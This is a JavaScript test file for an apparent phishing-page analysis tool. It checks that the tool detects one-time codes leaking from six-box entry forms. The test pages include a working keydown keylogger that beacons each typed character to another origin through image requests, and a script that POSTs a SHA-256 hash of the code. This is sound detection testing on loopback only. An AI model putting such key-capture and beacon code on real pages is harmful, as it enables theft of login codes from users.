'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A code typed one character per box, sent one character per request, or as a hash. A key logger on a
// one-time-code page sends each key as it is pressed; the boxes are one-character fields, so the rule for a field (one character per
// request) never applied to them, and the rules for a code look for the whole code only: nothing was reported. And a page that
// hashes the code before sending it left no finding either.
// Page A: six boxes; a key handler on the document sends each key to another site (localhost, while the page is 127.0.0.1) as the
//   value of "c" in an address, with a counter beside it, and as the last part of an address path. Expected: typed-secret-sent for
//   each sender (per_box), citing the requests, the code in neither.
// Page B: the page sends the SHA-256 of the joined code. Expected: typed-value-hash-sent with code_boxes.
// Page C (control): the code typed is 123456 and the page sends a counter per key (n=1, n=2 ...): a weak code is never matched one
//   character per request, so nothing is reported. Page D (control): a strong code, and per key the page sends the index of the box
//   and a constant: nothing either.
// Loopback only; the codes are made up.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib'); const crypto = require('crypto');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const CODE = '482913'; // made up
const BOXES = [1, 2, 3, 4, 5, 6].map((n) => `<input type="tel" inputmode="numeric" maxlength="1" name="d${n}" style="width:40px;height:44px;font-size:24px;text-align:center">`).join('');
const HEAD = `<!doctype html><html><body><h1>Enter the code we sent you</h1><form onsubmit="return false"><div class="row">${BOXES}</div></form>
<script>
var boxes = [].slice.call(document.querySelectorAll('.row input')); var other = location.protocol + '//localhost:' + location.port; var n = 0;
boxes.forEach(function (b, i) { b.addEventListener('input', function () { if (b.value && boxes[i + 1]) boxes[i + 1].focus(); done(); }); });
function joined() { return boxes.map(function (x) { return x.value; }).join(''); }
`;
const PAGE_A = HEAD + `function done() {}
document.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; n += 1; new Image().src = other + '/hit/k?c=' + encodeURIComponent(e.key) + '&n=' + n + '&t=' + Date.now(); new Image().src = other + '/hit/p/' + encodeURIComponent(e.key) + '.gif'; });
</script></body></html>`;
const PAGE_B = HEAD + `var sent = false; async function done() { var code = joined(); if (code.length !== 6 || sent) return; sent = true; var d = new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(code))); var hex = ''; for (var i = 0; i < d.length; i++) hex += ('0' + d[i].toString(16)).slice(-2);
  fetch(other + '/hit/hash', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ user: 'someone', h: hex }) }); }
</script></body></html>`;
const PAGE_C = HEAD + `function done() {}
document.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; n += 1; new Image().src = other + '/hit/k?n=' + n + '&t=' + Date.now(); });
</script></body></html>`;
const PAGE_D = HEAD + `function done() {}
document.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; n += 1; new Image().src = other + '/hit/k?box=' + (n - 1) + '&v=4&len=' + n + '&t=' + Date.now(); });
</script></body></html>`;

function run(PAGE, id, code) {
  return new Promise((resolve, reject) => {
    const hits = [];
    const srv = http.createServer((q, s) => {
      if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
      if (q.url.startsWith('/hit/')) { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.push(q.url + ' ' + Buffer.concat(b).toString()); s.end('ok'); }); return; }
      s.end('');
    });
    srv.listen(0, () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '4000', FWR_LURE_TYPE: code, FWR_LURE_TYPE_FIELD: 'tel,text', FWR_LURE_TYPE_BOXES: '1', FWR_LURE_TYPE_KEYS: 'real' };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
      child.on('exit', (c) => { srv.close(); resolve({ code: c, log, hits }); });
      child.on('error', reject);
    });
  });
}
async function load(r, id) {
  assert.equal(r.code, 0, r.log.slice(-1500)); const m = r.log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
  const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
  const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
  assert.equal(ev.filter((e) => e.type === 'field-group').length, 1, id + ': the row of boxes was recognised');
  assert.ok(ev.filter((e) => e.type === 'keydown' && e.code_box).every((e) => e.key === '[REDACTED]' || e.key.length > 1), id + ': the keys of the boxes are withheld');
  return { ev, hits: r.hits, case_id: m[1], typed: ev.filter((e) => /^typed-/.test(e.type)) };
}
const brief = (list) => JSON.stringify(list.map((e) => [e.type, e.field_label, e.encoding, e.host, e.per_box, e.code_boxes]));

(async () => {
  // A: each key sent on its own
  const a = await load(await run(PAGE_A, 'code-per-box', CODE), 'A');
  assert.equal(a.hits.filter((h) => h.startsWith('/hit/k?')).length, 6, 'A: the page sent six requests, one per key: ' + JSON.stringify(a.hits));
  const per = a.typed.filter((e) => e.type === 'typed-secret-sent' && e.per_box === true); assert.equal(per.length, 2, 'A: both senders are found: ' + brief(a.typed));
  const named = per.find((e) => /as the value of "c"/.test(e.encoding)); const inPath = per.find((e) => /last part of the address path/.test(e.encoding)); assert.ok(named && inPath, 'A: one by name, one in the path: ' + brief(per));
  for (const f of per) { assert.equal(f.code_boxes, 6); assert.equal(f.matched_chars, 6); assert.equal(f.whole_value, true); assert.equal(f.host, 'localhost'); assert.equal(f.same_site, false); assert.ok(Array.isArray(f.request_event_ids) && f.request_event_ids.length === 6, 'A: the six requests are cited');
    const cited = f.request_event_ids.map((id) => a.ev.find((e) => e.event_id === id)); assert.ok(cited.every((e) => e && e.type === 'network-request' && /localhost/.test(e.url)), 'A: and are requests to the other site'); assert.ok(!JSON.stringify(f).includes(CODE), 'A: the finding does not hold the code'); }
  assert.deepEqual(named.request_event_ids.map((id) => new URL(a.ev.find((e) => e.event_id === id).url).searchParams.get('c')).join(''), CODE, 'A: the cited requests carry the code, one character each, in order');
  assert.ok(!/[0-9]/.test(String(inPath.url).replace(/^http:\/\/localhost:[0-9]+/, '')), 'A: the address in the finding does not hold a digit of the code: ' + inPath.url);
  { const M = require('../lib/case-model'); a.ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: a.case_id }, events: a.ev, artifacts: [] }); const es = mod.events || a.ev; const o = M.deriveObservations(mod, es, M.extractIndicators(mod, es)).find((x) => x.id === 'code-boxes-sent');
    assert.ok(o && o.weight === 'high' && /one character per request/.test(o.detail) && !/carried the whole code/.test(o.detail), 'A: the case model says the code left one character per request: ' + JSON.stringify(o)); }
  // B: the hash of the code
  const b = await load(await run(PAGE_B, 'code-hash', CODE), 'B'); const hex = crypto.createHash('sha256').update(CODE).digest('hex');
  assert.ok(b.hits.some((h) => h.startsWith('/hit/hash') && h.includes(hex)), 'B: the page sent the hash: ' + JSON.stringify(b.hits));
  const hf = b.typed.filter((e) => e.type === 'typed-value-hash-sent'); assert.ok(hf.length === 1 && hf[0].code_boxes === 6 && hf[0].host === 'localhost' && hf[0].algorithm === 'SHA-256', 'B: the hash of the code is found: ' + brief(b.typed));
  assert.ok(!JSON.stringify(hf).includes(hex.slice(0, 12)) && !JSON.stringify(hf).includes(CODE), 'B: the finding holds neither the hash nor the code');
  // C: a weak code and a counter; D: a strong code, the box index and a constant
  const c = await load(await run(PAGE_C, 'code-counter', '123456'), 'C'); assert.equal(c.hits.length, 6, 'C: the page sent its counter'); assert.equal(c.typed.length, 0, 'C: a counter beside a weak code is not the code: ' + brief(c.typed));
  const d = await load(await run(PAGE_D, 'code-index', CODE), 'D'); assert.equal(d.hits.length, 6, 'D: the page sent its index'); assert.equal(d.typed.length, 0, 'D: an index and a constant are not the code: ' + brief(d.typed));
  console.log(JSON.stringify({ ok: true, test: 'a code typed in boxes, sent one character per request or as a hash', per_box: per.length, hash: hf.length }));
})().catch((e) => { console.error(e && e.stack || e); process.exit(1); });
